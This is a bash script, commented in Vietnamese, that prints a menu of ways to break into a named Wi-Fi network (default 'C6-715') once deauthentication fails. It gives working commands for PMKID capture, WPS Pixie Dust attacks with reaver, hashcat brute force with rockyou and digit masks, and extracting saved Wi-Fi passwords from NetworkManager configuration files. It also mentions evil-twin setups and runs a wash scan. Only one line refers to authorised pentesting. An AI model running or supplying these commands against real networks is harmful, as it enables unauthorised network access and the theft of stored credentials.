#!/usr/bin/env bash
# Các hướng thay thế khi deauth/handshake không được
# Usage: ./alt-vectors.sh [SSID]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
SSID="${1:-C6-715}"

echo "=== Hướng thay thế cho '$SSID' ==="
echo ""

echo "## 1. PMKID (không cần client — thử trước handshake)"
echo "   sudo ./pmkid-capture.sh '$SSID' wlan0 90"
echo "   ./crack-rockyou.sh '$SSID'"
echo ""

echo "## 2. Lấy pass đã lưu (nhanh nhất nếu từng connect)"
echo "   nmcli -s -g 802-11-wireless-security.psk connection show"
echo "   grep psk= ~/.config/NetworkManager/system-connections/*"
echo ""

echo "## 3. WPS / Pixie Dust"
echo "   sudo ./wps-scan.sh '$SSID'"
echo "   sudo reaver -i wlan0mon -b <BSSID> -K 1 -vv"
echo ""

echo "## 4. Hashcat + rockyou (cần handshake hoặc PMKID)"
echo "   ./crack-rockyou.sh '$SSID'"
echo "   hashcat -m 22000 -a 3 captures/*.hc22000 ?d?d?d?d?d?d?d?d"
echo ""

echo "## 5. Card USB ngoài (fix Intel SIGSEGV / wlan0mon down)"
echo "   Alfa AWUS036ACH / TP-Link TL-WN722N v1"
echo ""

echo "## 6. PMF / 802.11w"
echo "   Deauth không ép reconnect → thử PMKID hoặc WPS"
echo ""

echo "## 7. Pentest nội bộ (được phép)"
echo "   Hỏi IT · tem router · evil twin (lab riêng)"
echo ""

if [[ $EUID -eq 0 ]] && command -v wash >/dev/null && ip link show wlan0mon &>/dev/null; then
  echo "WPS trong vùng (wash):"
  wash -i wlan0mon 2>/dev/null | head -8 || true
else
  echo "WPS scan: sudo ./wps-scan.sh '$SSID'"
fi
